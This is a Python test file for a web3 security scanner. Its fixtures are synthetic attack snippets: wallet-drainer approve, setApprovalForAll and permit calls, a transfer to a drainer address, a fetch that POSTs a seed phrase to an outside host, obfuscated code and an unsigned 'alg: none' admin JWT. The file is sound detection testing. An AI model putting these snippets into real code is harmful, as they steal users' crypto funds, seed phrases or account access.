"""Smoke tests for the v2 scanner modules — synthetic inputs, no network."""
from __future__ import annotations

import asyncio

from sentinelscan.findings import FindingBucket, Severity
from sentinelscan.modules import (
    dependency_module,
    intel_module,
    jwt_module,
    obfuscation_module,
    wallet_intent_module,
)
from sentinelscan.risk_score import score_bucket


def _run(coro):
    return asyncio.run(coro)


# ---------------------------------------------------------------------------
# wallet_intent_module
# ---------------------------------------------------------------------------
def test_wallet_intent_unlimited_approve_is_critical():
    bucket = FindingBucket()
    js = """
    async function drainerFlow(tok) {
      await tok.approve('0xdeadbeefdeadbeefdeadbeefdeadbeefdeadbeef',
        ethers.constants.MaxUint256);
    }
    """
    _run(wallet_intent_module.run(
        "https://victim.example",
        bucket,
        {"text": {"https://victim.example/app.js": js}},
    ))
    approvals = [f for f in bucket.items if f.module == "wallet.intent"]
    assert approvals, "expected wallet.intent finding"
    assert any(f.severity == Severity.CRITICAL for f in approvals)


def test_wallet_intent_set_approval_for_all_true():
    bucket = FindingBucket()
    js = 'nft.setApprovalForAll("0xcafebabecafebabecafebabecafebabecafebabe", true)'
    _run(wallet_intent_module.run(
        "https://victim.example",
        bucket,
        {"text": {"https://victim.example/app.js": js}},
    ))
    hits = [f for f in bucket.items if "setApprovalForAll" in f.title]
    assert hits and any(f.severity >= Severity.HIGH for f in hits)


def test_wallet_intent_permit_infinite_deadline():
    bucket = FindingBucket()
    js = """
    tok.permit(owner, '0xbadbadbadbadbadbadbadbadbadbadbadbadbadb',
      115792089237316195423570985008687907853269984665640564039457584007913129639935,
      99999999999, v, r, s);
    """
    _run(wallet_intent_module.run(
        "https://victim.example",
        bucket,
        {"text": {"https://victim.example/app.js": js}},
    ))
    hits = [f for f in bucket.items if f.module == "wallet.intent"]
    assert any(f.severity == Severity.CRITICAL for f in hits)


# ---------------------------------------------------------------------------
# intel_module
# ---------------------------------------------------------------------------
def test_intel_known_drainer_address_critical():
    bucket = FindingBucket()
    js = (
        "const sink = '0x0000db5c8b030ae20308ac975898e09741e70000';\n"
        "await token.transfer(sink, balance);"
    )
    _run(intel_module.run(
        "https://victim.example",
        bucket,
        {"text": {"https://victim.example/main.js": js}},
    ))
    hits = [f for f in bucket.items if f.module == "intel.drainer"]
    assert hits and hits[0].severity == Severity.CRITICAL


def test_intel_phishing_host_reference():
    bucket = FindingBucket()
    js = "fetch('https://seedreveal.io/collect', {method:'POST', body: seed})"
    _run(intel_module.run(
        "https://victim.example",
        bucket,
        {"text": {"https://victim.example/main.js": js}},
    ))
    assert any(f.module == "intel.host" for f in bucket.items)


# ---------------------------------------------------------------------------
# obfuscation_module
# ---------------------------------------------------------------------------
def test_obfuscation_fingerprint_hit():
    bucket = FindingBucket()
    # Build a payload that clearly matches obfuscator.io pattern
    js = "var _0xabcd = ['x','y','z'];\n" + ("var _0xabcd12 = function(_0xdead, _0xbeef){return _0xabcd[_0xdead-0x0];};\n" * 10) + "x" * 5000
    _run(obfuscation_module.run(
        "https://victim.example",
        bucket,
        {"text": {"https://victim.example/obf.js": js}},
    ))
    assert any(f.module.startswith("obfuscation") for f in bucket.items)


# ---------------------------------------------------------------------------
# jwt_module
# ---------------------------------------------------------------------------
def test_jwt_alg_none_is_critical():
    import base64, json
    header = base64.urlsafe_b64encode(
        json.dumps({"alg": "none", "typ": "JWT"}).encode()).rstrip(b"=").decode()
    payload = base64.urlsafe_b64encode(
        json.dumps({"sub": "admin", "role": "root"}).encode()).rstrip(b"=").decode()
    token = f"{header}.{payload}."
    bucket = FindingBucket()
    _run(jwt_module.run(
        "https://victim.example",
        bucket,
        {"text": {"https://victim.example/app.js": f"const t = '{token}';"}},
    ))
    hits = [f for f in bucket.items if f.module == "jwt"]
    assert hits and any(f.severity == Severity.CRITICAL for f in hits)


# ---------------------------------------------------------------------------
# dependency_module
# ---------------------------------------------------------------------------
def test_dependency_vulnerable_ethers_flagged():
    bucket = FindingBucket()
    # Bundle preamble style
    js = "/*! ethers v5.6.0 */\nconst e = require('ethers');"
    _run(dependency_module.run(
        "https://victim.example",
        bucket,
        {"text": {"https://victim.example/bundle.js": js}},
    ))
    hits = [f for f in bucket.items if f.module == "deps.vulnerable"]
    assert hits and hits[0].severity == Severity.HIGH


# ---------------------------------------------------------------------------
# risk_score
# ---------------------------------------------------------------------------
def test_risk_score_drainer_forces_malicious():
    bucket = FindingBucket()
    js = "const s = '0x0000db5c8b030ae20308ac975898e09741e70000';"
    _run(intel_module.run(
        "https://victim.example",
        bucket,
        {"text": {"https://victim.example/main.js": js}},
    ))
    report = score_bucket(bucket)
    assert report.verdict == "MALICIOUS"
    assert report.score >= 90


def test_risk_score_clean_bucket_is_safe():
    bucket = FindingBucket()
    report = score_bucket(bucket)
    assert report.verdict == "SAFE"
    assert report.score == 0.0
